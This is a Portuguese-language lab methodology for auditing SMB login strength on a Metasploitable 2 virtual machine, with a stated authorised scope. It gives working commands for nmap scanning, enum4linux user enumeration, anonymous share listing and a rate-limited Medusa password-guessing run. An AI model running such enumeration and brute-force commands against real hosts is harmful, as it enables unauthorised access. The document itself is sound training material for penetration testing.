# Metodologia de execução

## 1. Escopo

- **Alvo autorizado:** somente a VM Metasploitable 2 pertencente ao laboratório.
- **Serviço avaliado:** SMB, normalmente associado às portas TCP 139 e 445.
- **Objetivo:** avaliar, de forma controlada, a resistência da autenticação a uma lista pequena de credenciais de teste.
- **Fora do escopo:** qualquer outro host, rede, serviço, conta real ou tentativa de persistência/exploração além da validação prevista.

## 2. Reconhecimento

```bash
nmap -sV -p 139,445 "$ALVO" -oN logs/nmap-smb.txt
```

Registrar as portas encontradas, o estado e a identificação do serviço. Se as portas não responderem, não presumir que SMB está ativo.

## 3. Enumeração

```bash
enum4linux -U "$ALVO" | tee logs/enum4linux-users.txt
smbclient -L "//$ALVO" -N | tee logs/smb-shares-anon.txt
```

A enumeração deve orientar a seleção de usuários. A saída varia conforme a configuração do Samba; uma falha ou ausência de dados também é um resultado válido e deve ser documentado.

## 4. Preparação de wordlists

Manter listas pequenas e compostas apenas por contas de laboratório observadas ou fornecidas pelo próprio exercício. Não incluir nomes, senhas ou qualquer dado de pessoas reais.

## 5. Auditoria com Medusa

Antes da execução, verificar o módulo SMB:

```bash
medusa -d
medusa -M smbnt -q
```

Execução controlada:

```bash
medusa -h "$ALVO" \\
  -U wordlists/users_smb.txt \\
  -P wordlists/passwords_smb.txt \\
  -M smbnt \\
  -t 2 \\
  -f \\
  -O logs/medusa-smb.txt
```

A opção `-t 2` limita o número de logins simultâneos a dois. `-f` interrompe o teste desse host após a primeira combinação válida. O resultado depende da versão do Medusa, do módulo instalado e da configuração SMB do alvo.

## 6. Validação

Se houver credencial válida, validá-la manualmente com `smbclient` e a senha digitada no prompt, sem passá-la como argumento:

```bash
smbclient -L "//$ALVO" -U "USUARIO_ENCONTRADO"
```

Não presumir que o usuário `msfadmin` necessariamente autentica no SMB: o login do console Linux e as contas efetivamente habilitadas no Samba podem diferir.

## 7. Encerramento

- Salvar logs sem senhas reais.
- Ocultar credenciais em capturas de tela.
- Não publicar wordlists extensas nem dados sensíveis.
- Restaurar o snapshot, se necessário.
- Registrar limitações e recomendações.
